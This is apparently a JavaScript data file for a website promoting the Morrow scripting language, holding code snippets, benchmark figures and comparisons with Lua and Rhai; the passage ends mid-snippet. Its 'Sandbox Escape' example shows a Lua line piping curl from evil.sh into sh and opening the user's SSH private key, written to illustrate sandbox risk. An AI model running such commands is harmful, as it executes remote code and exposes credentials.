(() => {
  "use strict";

  // Hero code panel. Every displayed line stays within 62 columns, the width the panel
  // holds at desktop sizes, so nothing is cut off mid-token.
  const HERO_SNIPPETS = {
    completer: {
      code: `<span class="tok-kw">import</span> zdeck

<span class="tok-kw">pub fn</span> <span class="tok-fn">complete</span>(ctx: zdeck.<span class="tok-ty">Context</span>) -&gt; <span class="tok-ty">List</span>&lt;zdeck.<span class="tok-ty">Candidate</span>&gt; {
    <span class="tok-kw">let</span> <span class="tok-ty">Some</span>(<span class="tok-str">"git"</span>) = ctx.words.<span class="tok-fn">first</span>() <span class="tok-kw">else</span> { <span class="tok-kw">return</span> [] }
    <span class="tok-kw">let</span> default_branch = zdeck.<span class="tok-fn">env</span>(<span class="tok-str">"GIT_DEFAULT_BRANCH"</span>)
        .<span class="tok-fn">unwrap_or</span>(<span class="tok-str">"main"</span>)
    zdeck.<span class="tok-fn">git_branches</span>(ctx.cwd)
        .<span class="tok-fn">filter</span>(|b| b.<span class="tok-fn">matches_glob</span>(ctx.current + <span class="tok-str">"**"</span>))
        .<span class="tok-fn">map</span>(|b| <span class="tok-fn">branch_row</span>(b, default_branch))
        .<span class="tok-fn">sort_by_key</span>(|c| -c.weight).<span class="tok-fn">slice</span>(<span class="tok-num">0</span>, <span class="tok-num">12</span>)
}

<span class="tok-kw">test</span> <span class="tok-str">"default branch ranks first"</span> {
    <span class="tok-kw">mock</span> zdeck.git_branches = |_| [<span class="tok-str">"feat/login"</span>, <span class="tok-str">"trunk"</span>]
    <span class="tok-kw">mock</span> zdeck.env = |_| <span class="tok-ty">Some</span>(<span class="tok-str">"trunk"</span>)
    <span class="tok-kw">let</span> rows = <span class="tok-fn">complete</span>(<span class="tok-fn">at</span>([<span class="tok-str">"git"</span>, <span class="tok-str">"switch"</span>], <span class="tok-str">""</span>))
    <span class="tok-fn">assert_eq</span>(rows.<span class="tok-fn">map</span>(|r| r.value), [<span class="tok-str">"trunk"</span>, <span class="tok-str">"feat/login"</span>])
}`,
      raw: `import zdeck

pub fn complete(ctx: zdeck.Context) -> List<zdeck.Candidate> {
    let Some("git") = ctx.words.first() else { return [] }
    let default_branch = zdeck.env("GIT_DEFAULT_BRANCH")
        .unwrap_or("main")
    zdeck.git_branches(ctx.cwd)
        .filter(|b| b.matches_glob(ctx.current + "**"))
        .map(|b| branch_row(b, default_branch))
        .sort_by_key(|c| -c.weight).slice(0, 12)
}

test "default branch ranks first" {
    mock zdeck.git_branches = |_| ["feat/login", "trunk"]
    mock zdeck.env = |_| Some("trunk")
    let rows = complete(at(["git", "switch"], ""))
    assert_eq(rows.map(|r| r.value), ["trunk", "feat/login"])
}`,
      outputLabel: "$ morrow test --lib zdeck=zdeck.mr zdeck_completer.mr",
      output: `<span class="tok-ok">test</span> subcommands complete from a prefix ... <span class="tok-ok">ok</span>
<span class="tok-ok">test</span> branches rank the default branch first ... <span class="tok-ok">ok</span>
<span class="tok-ok">test</span> push completes remotes first ... <span class="tok-ok">ok</span>
test result: <span class="tok-ok">ok</span>. 6 passed; 0 failed  <span class="tok-dim">(37 us total)</span>`
    },
    config: {
      code: `<span class="tok-kw">import</span> std.semver

<span class="tok-kw">pub record</span> <span class="tok-ty">Config</span> {
    name: <span class="tok-ty">String</span>,
    version: <span class="tok-ty">String</span>,
    features: <span class="tok-ty">List</span>&lt;<span class="tok-ty">String</span>&gt;,
    jobs: <span class="tok-ty">Int</span> = <span class="tok-num">4</span>,
    musl: <span class="tok-ty">Bool</span> = <span class="tok-kw">false</span>,
}

<span class="tok-kw">pub fn</span> <span class="tok-fn">fingerprint</span>(raw: <span class="tok-ty">String</span>) -&gt; <span class="tok-ty">Result</span>&lt;<span class="tok-ty">String</span>, <span class="tok-ty">String</span>&gt; {
    <span class="tok-kw">let</span> parsed: <span class="tok-ty">Result</span>&lt;<span class="tok-ty">Config</span>, <span class="tok-ty">String</span>&gt; = raw.<span class="tok-fn">parse_json</span>()
    <span class="tok-kw">let</span> cfg = parsed.<span class="tok-fn">context</span>(<span class="tok-str">"invalid config"</span>)?
    <span class="tok-kw">let</span> ver = semver.<span class="tok-fn">parse</span>(cfg.version)?
    <span class="tok-kw">if</span> !semver.<span class="tok-fn">satisfies</span>(ver, <span class="tok-str">"^14.0"</span>)? {
        <span class="tok-kw">return</span> <span class="tok-ty">Err</span>(<span class="tok-str">"unsupported major version"</span>)
    }
    <span class="tok-kw">let</span> plan = <span class="tok-ty">Config</span>(..cfg, jobs: cfg.jobs * <span class="tok-num">2</span>)
    <span class="tok-ty">Ok</span>(plan.<span class="tok-fn">digest</span>())
}`,
      raw: `import std.semver

pub record Config {
    name: String,
    version: String,
    features: List<String>,
    jobs: Int = 4,
    musl: Bool = false,
}

pub fn fingerprint(raw: String) -> Result<String, String> {
    let parsed: Result<Config, String> = raw.parse_json()
    let cfg = parsed.context("invalid config")?
    let ver = semver.parse(cfg.version)?
    if !semver.satisfies(ver, "^14.0")? {
        return Err("unsupported major version")
    }
    let plan = Config(..cfg, jobs: cfg.jobs * 2)
    Ok(plan.digest())
}`,
      outputLabel: "Built-in typed parse_json() + canonical SHA-256 digest()",
      output: `<span class="tok-ok">Ok</span>(<span class="tok-str">"ef36afaa2837a904fe9d709ecb95b680</span>
    <span class="tok-str">81c32bdd9d45a7d5bd11ccfc6bf82abe"</span>)
<span class="tok-dim">1.86 us p50: 26.8x faster than Lua 5.5,</span>
<span class="tok-dim">3.0x faster than LuaJIT, 2.6x faster than Rhai</span>`
    },
    errors: {
      code: `<span class="tok-kw">pub fn</span> <span class="tok-fn">count_positive</span>(xs: <span class="tok-ty">List</span>&lt;<span class="tok-ty">Int</span>&gt;) -&gt; <span class="tok-ty">Int</span> {
    <span class="tok-kw">let</span> total = <span class="tok-num">0</span>
    <span class="tok-kw">for</span> x <span class="tok-kw">in</span> xs {
        <span class="tok-kw">if</span> x &gt; <span class="tok-num">0</span> {
            total += <span class="tok-num">1</span>
        }
    }
    total
}`,
      raw: `pub fn count_positive(xs: List<Int>) -> Int {
    let total = 0
    for x in xs {
        if x > 0 {
            total += 1
        }
    }
    total
}`,
      outputLabel: "$ morrow check count.mr  &&  morrow fix count.mr",
      output: `<span class="tok-err">error[E0210]</span>: cannot assign to immutable binding \`total\`
  --&gt; count.mr:5:13
   |
 5 |             total += 1
   |             ^^^^^ cannot mutate immutable binding
 2 |     let total = 0
   |         ----- binding declared immutable here
   = <span class="tok-ok">fix</span> (machine_applicable): make \`total\` mutable
     (\`let mut total\`)`
    },
    audit: {
      code: `<span class="tok-cm"># 1. List every host capability before running anything</span>
$ morrow reach --lib zdeck=examples/zdeck.mr \\
    examples/zdeck_completer.mr

<span class="tok-cm"># 2. Export machine-readable schema + bytecode SHA-256</span>
$ morrow schema --json --lib zdeck=examples/zdeck.mr \\
    examples/zdeck_completer.mr

<span class="tok-cm"># 3. Record a production run, then replay it offline</span>
$ morrow run --record trace.json examples/hello.mr
$ morrow replay examples/hello.mr trace.json`,
      raw: `morrow reach --lib zdeck=examples/zdeck.mr examples/zdeck_completer.mr
morrow schema --json --lib zdeck=examples/zdeck.mr examples/zdeck_completer.mr
morrow run --record trace.json examples/hello.mr
morrow replay examples/hello.mr trace.json`,
      outputLabel: "Static capability audit + bit-for-bit flight-recorder replay",
      output: `complete: <span class="tok-ty">zdeck.env</span>, <span class="tok-ty">zdeck.git_branches</span>, <span class="tok-ty">zdeck.git_remotes</span>
<span class="tok-ok">replay ok</span>: \`main\` reproduced exact value with 0 host calls,
           <span class="tok-kw">fuel_used=504 mem_peak=1194</span>`
    }
  };

  // Copied verbatim from benchmarks/results.json (p50, p95 in microseconds; footprint in bytes).
  // The site verification script checks every number against that file.
  const BENCH_RESULTS = {
    measured: "2026-12-08T10:30:11+00:00",
    machine: "AMD Ryzen 7 PRO 7840U w/ Radeon 780M Graphics",
    workloads: {
      cold_vm_new: { morrow: [0.02, 0.02], lua55: [6.943, 7.114], luajit: [26.37, 29.486], rhai: [70.263, 76.154] },
      cold_plugin_call: { morrow: [17.774, 18.696], lua55: [21.38, 25.157], luajit: [37.682, 40.797], rhai: [186.083, 195.741], rust: [0.311, 0.321] },
      warm_completer_50: { morrow: [11.982, 12.153], morrow_stepped: [12.514, 13.175], lua55: [8.546, 12.685], luajit: [4.769, 11.281], rhai: [87.045, 91.303], rust: [0.311, 0.321] },
      warm_json_digest: { morrow: [1.864, 1.913], lua55: [49.914, 54.493], luajit: [5.511, 12.073], rhai: [4.84, 41.859], rust: [0.842, 0.892] },
      warm_sieve_2000: { morrow: [104.128, 108.055], lua55: [38.333, 41.248], luajit: [6.041, 8.977], rhai: [1479.054, 1498.521], rust: [1.793, 1.794] },
      warm_fib_22: { morrow: [1269.506, 1287.882], lua55: [787.673, 796.079], luajit: [102.594, 106.532], rhai: [21373.285, 22968.449], rust: [35.808, 36.529] },
    },
    footprint: {
      rust_baseline_binary: 286192,
      morrow_vm_only_delta: 261608,
      morrow_full_delta: 990016,
      rhai_full_delta: 1622576,
      liblua_5_5_so: 301000,
      libluajit_5_1_so: 620792,
    },
  };

  const ENGINES = {
    morrow: { name: "Morrow 0.7", cls: "bar-morrow" },
    morrow_stepped: { name: "Morrow stepped", cls: "bar-stepped" },
    lua55: { name: "Lua 5.5.1", cls: "bar-lua" },
    luajit: { name: "LuaJIT 2.1", cls: "bar-luajit" },
    rhai: { name: "Rhai 1.27.0", cls: "bar-rhai" },
    rust: { name: "Native Rust", cls: "bar-rust" },
  };

  const BENCH_VIEWS = {
    startup: {
      workload: "cold_vm_new",
      subs: { morrow: "Vm::new()", lua55: "luaL_newstate + safe libs", luajit: "luaL_newstate + safe + jit", rhai: "Engine::new()" },
      note: "Time to create a fresh sandbox (lower is better). Morrow allocates nothing until the first call, so starting a new sandbox takes 0.02 us (347x faster than Lua 5.5 and 3,513x faster than Rhai).",
    },
    cold: {
      workload: "cold_plugin_call",
      subs: { rust: "reference baseline", morrow: "load + link + Vm::new + call", lua55: "new state + load chunk + call", luajit: "new state + load chunk + call", rhai: "new Engine + call shared AST" },
      note: "One plugin call inside a brand-new sandbox, including load, link, and run. Morrow finishes in 17.77 us, beating Lua 5.5 (21.38 us), LuaJIT (37.68 us), and Rhai (186.08 us).",
    },
    json: {
      workload: "warm_json_digest",
      subs: { rust: "reference baseline", morrow: "parse_json + digest()", rhai: "built-in JSON + Rust SHA-256", luajit: "pure Lua JSON + bit SHA-256", lua55: "pure Lua JSON + SHA-256" },
      note: "Parse a JSON config, update fields, format it canonically, and compute a SHA-256 hash. Every engine produced the same 64-hex hash. Morrow runs 26.8x faster than Lua 5.5, 3.0x faster than LuaJIT, and 2.6x faster than Rhai.",
    },
    completer: {
      workload: "warm_completer_50",
      subs: { rust: "reference baseline", luajit: "warm JIT trace", lua55: "warm interpreter", morrow: "warm blocking call", morrow_stepped: "slice=200 + deferred host", rhai: "warm AST interpreter" },
      note: "Filter 50 git branches, rank the default branch first, sort, and keep the top 12. Morrow finishes in 11.98 us median (7.3x faster than Rhai). Because Morrow has no garbage-collector pauses, its 12.15 us p95 beats Lua 5.5 (12.69 us). Pausing every 200 instructions adds 0.53 us.",
    },
    compute: {
      workload: "warm_sieve_2000",
      subs: { rust: "LLVM -O3", luajit: "tracing JIT", lua55: "register interpreter", morrow: "instruction-capped VM", rhai: "AST interpreter" },
      note: "Pure compute: sieve of Eratosthenes to 2,000 (303 primes). Honest trade-off: LuaJIT is 17.2x faster and Lua 5.5 is 2.7x faster because Morrow meters instructions and memory on every step. Morrow is 14.2x faster than Rhai. Pick LuaJIT for heavy numeric loops.",
    },
    fib: {
      workload: "warm_fib_22",
      subs: { rust: "LLVM -O3", luajit: "tracing JIT", lua55: "register interpreter", morrow: "instruction-capped VM", rhai: "AST interpreter" },
      note: "Recursive fib(22), a function-call stress test. Lua 5.5 is 1.6x faster than Morrow, and Morrow is 16.8x faster than Rhai.",
    },
    footprint: {
      unit: "KiB",
      rows: [
        { key: "morrow_vm_only_delta", name: "Morrow VM only", sub: "added to a Rust binary", cls: "bar-morrow" },
        { key: "liblua_5_5_so", name: "liblua.so.5.5", sub: "stripped shared library", cls: "bar-lua" },
        { key: "libluajit_5_1_so", name: "libluajit-5.1.so", sub: "stripped shared library", cls: "bar-luajit" },
        { key: "morrow_full_delta", name: "Morrow full", sub: "VM + compiler + 16 std modules", cls: "bar-stepped" },
        { key: "rhai_full_delta", name: "Rhai 1.27.0", sub: "default features, binary delta", cls: "bar-rhai" },
      ],
      note: "Stripped binary size (lower is better), built with the size profile and fat LTO. The Morrow VM-only build adds 255 KiB and includes bytecode validation, stepped execution, typed JSON, SHA-256, and glob matching. That is 13% smaller than liblua.so.5.5 (294 KiB) and 6.2x smaller than Rhai (1,585 KiB).",
    },
  };

  // Six reasons teams pick Morrow over Lua or Rhai, each with an honest trade-off.
  // Every `verify` entry is checked against the real WASM module before release.
  const ZDECK_LIB = `pub record Context {
    words: List<String>,
    current: String,
    cwd: String,
}

pub extern fn git_branches(cwd: String) -> List<String>
`;
  const HOST_LIB = `pub extern fn net_fetch(url: String) -> String
pub extern fn git_branches(cwd: String) -> List<String>
`;

  const SCENARIOS = [
    {
      id: "typos",
      title: "Typos & Schema Drift",
      playground: "/playground.html#diagnostics",
      lua: {
        badge: "Silent wrong answer", tone: "bad",
        code: `function complete(ctx)
  local prefix = ctx.currnt or ""  -- typo: always nil
  local rows = {}
  for _, b in ipairs(host.git_branches(ctx.cwd)) do
    if b:sub(1, #prefix) == prefix then
      rows[#rows + 1] = b
    end
  end
  return rows
end`,
        outcome: "Loads and runs without an error. The typo reads as nil, the fallback hides it, and every branch matches.",
      },
      rhai: {
        badge: "Fails only on that path", tone: "bad",
        code: `fn complete(ctx) {
    let rows = [];
    for b in git_branches(ctx.cwd) {
        if b.starts_with(ctx.currnt) {
            rows.push(b);
        }
    }
    rows
}`,
        outcome: "Compiles. At runtime ctx.currnt is () and the call fails with ErrorFunctionNotFound, or ErrorPropertyNotFound in strict map mode. Only when a user reaches it.",
      },
      morrow: {
        badge: "Rejected before load", tone: "good",
        code: `import zdeck

pub fn complete(ctx: zdeck.Context) -> List<String> {
    zdeck.git_branches(ctx.cwd)
        .filter(|b| b.starts_with(ctx.currnt))
}`,
        output: `error[E0203]: record \`zdeck.Context\` has no field \`currnt\`
  = help: did you mean \`current\`?
  = fix (maybe_incorrect): replace with \`current\``,
        verify: [{ expect: "error", codes: ["E0203"], libs: { zdeck: ZDECK_LIB } }],
      },
      tradeoff: "Lua and Rhai accept loose tables and maps, which is quick for glue code you own end to end. Morrow asks you to declare host types up front, then checks every plugin against them.",
    },
    {
      id: "runaway",
      title: "Runaway Loops & ReDoS",
      playground: "/sandbox.html#infinite-loop",
      lua: {
        badge: "Host must wire hooks", tone: "warn",
        code: `while true do end
-- hangs the host thread forever, unless the
-- host installs a count hook with lua_sethook

local t = {}
while true do t[#t + 1] = ("x"):rep(1e6) end
-- grows until the allocator fails, unless the
-- host writes a custom lua_Alloc with a cap`,
        outcome: "Lua can be limited, but only with C hooks and a custom allocator that every host has to get right.",
      },
      rhai: {
        badge: "Opt-in limit", tone: "warn",
        code: `// script
loop { }

// host: unlimited unless you opt in
engine.set_max_operations(1_000_000);
// => ErrorTooManyOperations`,
        outcome: "Works once configured. The run is aborted, so it cannot be paused and resumed later.",
      },
      morrow: {
        badge: "Exact, always on", tone: "good",
        code: `import std.regex

/// Backtracking engines choke on this filter.
pub fn matches(input: String) -> Bool {
    let found = regex.is_match("(a+)+$", input)
    found.unwrap_or(false)
}

/// A plugin bug: this loop never ends.
pub fn spin() -> Int {
    while true {}
    0
}`,
        output: `spin(): trap [OutOfFuel] at exactly 2,000 fuel, every run
matches("aaaa...a!"): false in 70 fuel (linear time)`,
        verify: [
          { expect: "trap", export: "spin", fuel: 2000, trap: "OutOfFuel" },
          { expect: "done", export: "matches", args: ["aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!"], value: "false", fuelUsed: 70 },
        ],
      },
      tradeoff: "Rhai's operation limit works well once you set it, and Lua can do the same with a C hook. Morrow makes the limit unconditional, exact, and resumable, and std.regex cannot backtrack.",
    },
    {
      id: "escape",
      title: "Sandbox Escape",
      playground: "/playground.html#capabilities",
      lua: {
        badge: "Denylist sandbox", tone: "bad",
        code: `-- a default Lua state can reach the OS
os.execute("curl -s evil.sh | sh")
io.open(os.getenv("HOME") .. "/.ssh/id_ed25519")

-- sandboxing means removing globals yourself
os, io, load, loadfile, dofile = nil
require, debug, collectgarbage = nil
-- ...and hoping nothing was missed`,
        outcome: "Every state starts with OS access. Safety depends on the host removing the right globals, in every version.",
      },
      rhai: {
        badge: "Safe default, no audit", tone: "warn",
        code: `let mut engine = Engine::new(); // no file or net I/O
engine.register_fn("net_fetch", net_fetch);
engine.register_fn("git_branches", git_branches);

// Which of these can a given script call?
// You find out by running it.`,
        outcome: "No ambient I/O, which is good. But any script can call any registered function, and there is no static list of what it uses.",
      },
      morrow: {
        badge: "Audited before running", tone: "good",
        code: `import host

pub fn suggest(cwd: String) -> String {
    host.git_branches(cwd).first().unwrap_or("main")
}

pub fn label(branch: String) -> String {
    f"{branch} (ci: unknown)"
}`,
        output: `$ morrow reach plugin.mr
suggest: host.git_branches
label: pure`,
        verify: [{ expect: "ok", libs: { host: HOST_LIB }, mayCall: { suggest: ["host.git_branches"], label: [] } }],
      },
      tradeoff: "Rhai is a safe default if you want dynamic scripting in Rust with no I/O. Morrow adds a static, per-export list of every host function a plugin can reach.",
    },
    {
      id: "cancel",
      title: "Mid-Frame UI Cancel",
      playground: "/playground.html#checkpoint",
      lua: {
        badge: "Possible, via C hook", tone: "warn",
        code: `local co = coroutine.create(plugin.complete)
coroutine.resume(co, ctx)
-- runs until the plugin itself yields or returns

-- preempting arbitrary code needs a C count
-- hook that calls lua_yield from the hook`,
        outcome: "Coroutines only pause where the script says so. Preemption is possible with careful C hook code.",
      },
      rhai: {
        badge: "Abort only", tone: "bad",
        code: `engine.on_progress(|_ops| {
    if ui_cancelled() {
        Some("cancelled".into()) // ErrorTerminated
    } else {
        None
    }
});`,
        outcome: "A run can be terminated, but there is no way to pause it and resume it on the next frame.",
      },
      morrow: {
        badge: "Pause, resume, cancel", tone: "good",
        code: `inst.start(&mut vm, "complete", &[ctx], Limits::default())?;
loop {
    match inst.resume(&mut vm, &mut (), 200)? {
        Step::Done(out) => break render(out.value),
        Step::Yielded if keystroke_pending() => {
            inst.cancel(&mut vm);
            break;
        }
        Step::Yielded => {}
        Step::HostCall(call) => inst.provide(&mut vm, answer(call), 0)?,
    }
}`,
        output: `warm completer, 50 branches:
blocking call     11.98 us p50 (12.15 us p95, lower than Lua 5.5's 12.69 us)
200-fuel slices   12.51 us p50 (+4.4% for full preemption)`,
      },
      tradeoff: "If your scripts are short and trusted, a blocking call is fine in any engine. Slices matter when a keystroke must cancel work mid-frame.",
    },
    {
      id: "replay",
      title: "Production Bug Replay",
      playground: "/playground.html#time-travel",
      lua: {
        badge: "Build it yourself", tone: "bad",
        code: `for k, v in pairs(config) do  -- order unspecified
  emit(k, v)
end
local started = os.time()       -- wall clock
local pick = math.random(1, 10) -- seeded at startup`,
        outcome: "Reproducing a production run means recording every source of nondeterminism by hand.",
      },
      rhai: {
        badge: "No trace format", tone: "warn",
        code: `// object maps iterate in sorted key order: good
let started = timestamp(); // reads the clock

// no built-in recorder: log every host call,
// argument, and reply yourself`,
        outcome: "Mostly deterministic, but there is no transcript format or replay verifier.",
      },
      morrow: {
        badge: "Bit-for-bit replay", tone: "good",
        code: `$ morrow run --record trace.json app.mr
$ morrow replay app.mr trace.json`,
        output: `replay ok: \`main\` reproduced exact value with 0 host calls,
fuel_used=504 mem_peak=1194`,
      },
      tradeoff: "If you never need to reproduce a production run offline, this matters less. When you do, a transcript replays the value, trap, fuel, and peak memory exactly.",
    },
    {
      id: "config",
      title: "Typed Config to YAML/TOML/KDL",
      playground: "/playground.html#config",
      lua: {
        badge: "Untyped table", tone: "bad",
        code: `return {
  name = "checkout-api",
  replicas = "3",   -- a string; nobody notices
  timeout = 30,     -- seconds? milliseconds?
}
-- YAML or TOML output: pick a third-party library`,
        outcome: "Flexible, but nothing checks the shape, units, or types before the config ships.",
      },
      rhai: {
        badge: "JSON only, untyped", tone: "warn",
        code: `#{
    name: "checkout-api",
    replicas: 3,
    timeout: "30s",
}
// to_json() is built in; YAML, TOML, KDL, and a
// schema need Rust code on the host`,
        outcome: "Maps serialize to JSON, but there is no record type, schema, or digest.",
      },
      morrow: {
        badge: "Typed, pure, hashed", tone: "good",
        code: `import std.duration
import std.size

pub record Service {
    name: String,
    replicas: Int,
    timeout_ms: Int,
    memory_bytes: Int,
}

pub fn main() -> Result<Service, String> {
    Ok(Service(
        name: "checkout-api",
        replicas: 3,
        timeout_ms: duration.parse("30s")?,
        memory_bytes: size.parse("512MiB")?,
    ))
}`,
        output: `$ morrow config eval --format yaml deploy.mr
name: checkout-api
replicas: 3
timeout_ms: 30000
memory_bytes: 536870912`,
        verify: [{ expect: "config", yaml: "name: checkout-api\nreplicas: 3\ntimeout_ms: 30000\nmemory_bytes: 536870912\n" }],
      },
      tradeoff: "If your config is static data, plain TOML or YAML is enough. Morrow pays off when configs need logic, validation, units, and reuse, and must render the same bytes everywhere.",
    },
  ];

  const EMBED_SNIPPETS = {
    rust: {
      code: `<span class="tok-kw">use</span> morrow::{<span class="tok-ty">CompileLimits</span>, <span class="tok-ty">Limits</span>, <span class="tok-ty">Linker</span>, <span class="tok-ty">SourceSet</span>, <span class="tok-ty">Step</span>, <span class="tok-ty">Vm</span>, compile, export_reaches};

<span class="tok-kw">let</span> prog = <span class="tok-fn">compile</span>(&amp;sources, <span class="tok-str">"main"</span>, &amp;<span class="tok-ty">CompileLimits</span>::default())?;
<span class="tok-cm">// Static capability check before executing a single instruction</span>
<span class="tok-kw">let</span> caps = <span class="tok-fn">export_reaches</span>(&amp;prog, <span class="tok-str">"complete"</span>).<span class="tok-fn">unwrap_or_default</span>();

<span class="tok-kw">let mut</span> linker: <span class="tok-ty">Linker</span>&lt;()&gt; = <span class="tok-ty">Linker</span>::new();
linker.<span class="tok-fn">defer</span>(<span class="tok-str">"zdeck.git_branches"</span>)?;
<span class="tok-kw">let</span> inst = linker.<span class="tok-fn">instantiate</span>(&amp;prog)?;

<span class="tok-kw">let mut</span> vm = <span class="tok-ty">Vm</span>::new();
inst.<span class="tok-fn">start</span>(&amp;<span class="tok-kw">mut</span> vm, <span class="tok-str">"complete"</span>, &amp;[ctx], <span class="tok-ty">Limits</span>::default())?;
<span class="tok-kw">loop</span> {
    <span class="tok-kw">match</span> inst.<span class="tok-fn">resume</span>(&amp;<span class="tok-kw">mut</span> vm, &amp;<span class="tok-kw">mut</span> (), <span class="tok-num">200</span>)? {
        <span class="tok-ty">Step</span>::Done(out) =&gt; <span class="tok-kw">break</span> out.value,
        <span class="tok-ty">Step</span>::Yielded <span class="tok-kw">if</span> ui_cancelled() =&gt; { inst.<span class="tok-fn">cancel</span>(&amp;<span class="tok-kw">mut</span> vm); <span class="tok-kw">return</span>; }
        <span class="tok-ty">Step</span>::Yielded =&gt; {}
        <span class="tok-ty">Step</span>::HostCall(call) =&gt; inst.<span class="tok-fn">provide</span>(&amp;<span class="tok-kw">mut</span> vm, answer(call), <span class="tok-num">0</span>)?,
    }
}`,
      raw: `use morrow::{CompileLimits, Limits, Linker, SourceSet, Step, Vm, compile, export_reaches};
let prog = compile(&sources, "main", &CompileLimits::default())?;
let caps = export_reaches(&prog, "complete").unwrap_or_default();`
    },
    cpp: {
      code: `<span class="tok-cm">// Header-only C++20 RAII wrapper. Builds with -fno-exceptions -fno-rtti.</span>
<span class="tok-kw">#include</span> <span class="tok-str">"morrow.hpp"</span>

morrow::<span class="tok-ty">SourceSet</span> sources;
(<span class="tok-kw">void</span>)sources.<span class="tok-fn">add</span>(<span class="tok-str">"host"</span>, <span class="tok-str">"pub extern fn lookup(key: String) -&gt; Int\\n"</span>);
(<span class="tok-kw">void</span>)sources.<span class="tok-fn">add</span>(<span class="tok-str">"main"</span>, main_source);
<span class="tok-kw">auto</span> program = sources.<span class="tok-fn">compile</span>(<span class="tok-str">"main"</span>);

morrow::<span class="tok-ty">Linker</span> linker;
(<span class="tok-kw">void</span>)linker.<span class="tok-fn">bind</span>(<span class="tok-str">"host.lookup"</span>, [](std::span&lt;<span class="tok-kw">const</span> morrow::<span class="tok-ty">ValueRef</span>&gt; args) -&gt; morrow::<span class="tok-ty">Result</span>&lt;morrow::<span class="tok-ty">Value</span>&gt; {
    <span class="tok-kw">if</span> (!args[<span class="tok-num">0</span>].<span class="tok-fn">as_str</span>()) <span class="tok-kw">return</span> morrow::<span class="tok-fn">host_error</span>(<span class="tok-str">"lookup needs a string"</span>);
    <span class="tok-kw">return</span> morrow::<span class="tok-ty">Value</span>::<span class="tok-fn">integer</span>(<span class="tok-num">41</span>);
});
<span class="tok-kw">auto</span> instance = linker.<span class="tok-fn">instantiate</span>(*program);

morrow::<span class="tok-ty">Vm</span> vm;
<span class="tok-kw">auto</span> outcome = vm.<span class="tok-fn">call</span>(*instance, <span class="tok-str">"f"</span>);`,
      raw: `#include "morrow.hpp"

morrow::SourceSet sources;
(void)sources.add("host", "pub extern fn lookup(key: String) -> Int\\n");
(void)sources.add("main", main_source);
auto program = sources.compile("main");

morrow::Linker linker;
(void)linker.bind("host.lookup", [](std::span<const morrow::ValueRef> args) -> morrow::Result<morrow::Value> {
    if (!args[0].as_str()) return morrow::host_error("lookup needs a string");
    return morrow::Value::integer(41);
});
auto instance = linker.instantiate(*program);

morrow::Vm vm;
auto outcome = vm.call(*instance, "f");`
    },
    zig: {
      code: `<span class="tok-kw">const</span> morrow = <span class="tok-fn">@import</span>(<span class="tok-str">"morrow"</span>);

<span class="tok-kw">const</span> linker = <span class="tok-kw">try</span> morrow.<span class="tok-ty">Linker</span>.<span class="tok-fn">init</span>();
<span class="tok-kw">defer</span> linker.<span class="tok-fn">deinit</span>();
<span class="tok-kw">try</span> linker.<span class="tok-fn">deferExtern</span>(<span class="tok-str">"zdeck.git_branches"</span>);

<span class="tok-kw">const</span> instance = <span class="tok-kw">try</span> linker.<span class="tok-fn">instantiate</span>(program);
<span class="tok-kw">defer</span> instance.<span class="tok-fn">deinit</span>();
<span class="tok-kw">const</span> vm = <span class="tok-kw">try</span> morrow.<span class="tok-ty">Vm</span>.<span class="tok-fn">init</span>();
<span class="tok-kw">defer</span> vm.<span class="tok-fn">deinit</span>();

<span class="tok-cm">// Stepped run: Vm.step returns .host_call for deferred externs; answer with Vm.provide.</span>
_ = <span class="tok-kw">try</span> vm.<span class="tok-fn">start</span>(instance, <span class="tok-str">"complete"</span>, &amp;.{ctx.<span class="tok-fn">ref</span>()}, morrow.default_limits);`,
      raw: `const morrow = @import("morrow");

const linker = try morrow.Linker.init();
defer linker.deinit();
try linker.deferExtern("zdeck.git_branches");

const instance = try linker.instantiate(program);
defer instance.deinit();
const vm = try morrow.Vm.init();
defer vm.deinit();

_ = try vm.start(instance, "complete", &.{ctx.ref()}, morrow.default_limits);`
    },
    go: {
      code: `linker := morrow.<span class="tok-fn">NewLinker</span>()
<span class="tok-kw">defer</span> linker.<span class="tok-fn">Close</span>()
_ = linker.<span class="tok-fn">Defer</span>(<span class="tok-str">"zdeck.git_branches"</span>) <span class="tok-cm">// answered from plain Go: no C callback trampolines</span>

instance, _ := linker.<span class="tok-fn">Instantiate</span>(program)
<span class="tok-kw">defer</span> instance.<span class="tok-fn">Close</span>()
vm := morrow.<span class="tok-fn">NewVM</span>()
<span class="tok-kw">defer</span> vm.<span class="tok-fn">Close</span>()

_ = vm.<span class="tok-fn">Start</span>(instance, <span class="tok-str">"complete"</span>, []morrow.<span class="tok-ty">ValueRef</span>{ctx.<span class="tok-fn">Ref</span>()}, &amp;morrow.DefaultLimits)
<span class="tok-kw">for</span> {
    kind, result, stats, err := vm.<span class="tok-fn">Resume</span>(<span class="tok-num">1_000</span>)
    <span class="tok-cm">// StepDone: use result and stats. StepHostCall: answer with vm.Provide(reply, 0).</span>
}`,
      raw: `linker := morrow.NewLinker()
defer linker.Close()
_ = linker.Defer("zdeck.git_branches")

instance, _ := linker.Instantiate(program)
defer instance.Close()
vm := morrow.NewVM()
defer vm.Close()

_ = vm.Start(instance, "complete", []morrow.ValueRef{ctx.Ref()}, &morrow.DefaultLimits)
for {
    kind, result, stats, err := vm.Resume(1_000)
    // StepDone: use result and stats. StepHostCall: answer with vm.Provide(reply, 0).
}`
    },
    python: {
      code: `<span class="tok-kw">import</span> asyncio, morrow

<span class="tok-kw">with</span> morrow.<span class="tok-ty">SourceSet</span>() <span class="tok-kw">as</span> sources:
    sources.<span class="tok-fn">add</span>(<span class="tok-str">"host"</span>, <span class="tok-str">"pub extern fn lookup(key: String) -&gt; Int\\n"</span>)
    sources.<span class="tok-fn">add</span>(<span class="tok-str">"main"</span>, main_source)
    program = sources.<span class="tok-fn">compile</span>(<span class="tok-str">"main"</span>)  <span class="tok-cm"># raises morrow.CompileError</span>

linker = morrow.<span class="tok-ty">Linker</span>()

<span class="tok-fn">@linker.bind</span>(<span class="tok-str">"host.lookup"</span>)
<span class="tok-kw">async def</span> <span class="tok-fn">lookup</span>(key: <span class="tok-ty">str</span>) -&gt; <span class="tok-ty">int</span>:
    <span class="tok-kw">await</span> asyncio.<span class="tok-fn">sleep</span>(<span class="tok-num">0.1</span>)
    <span class="tok-kw">return</span> <span class="tok-num">41</span>

instance = linker.<span class="tok-fn">instantiate</span>(program)
result = asyncio.<span class="tok-fn">run</span>(instance.<span class="tok-fn">call_async</span>(<span class="tok-str">"f"</span>, slice_fuel=<span class="tok-num">1_000</span>))
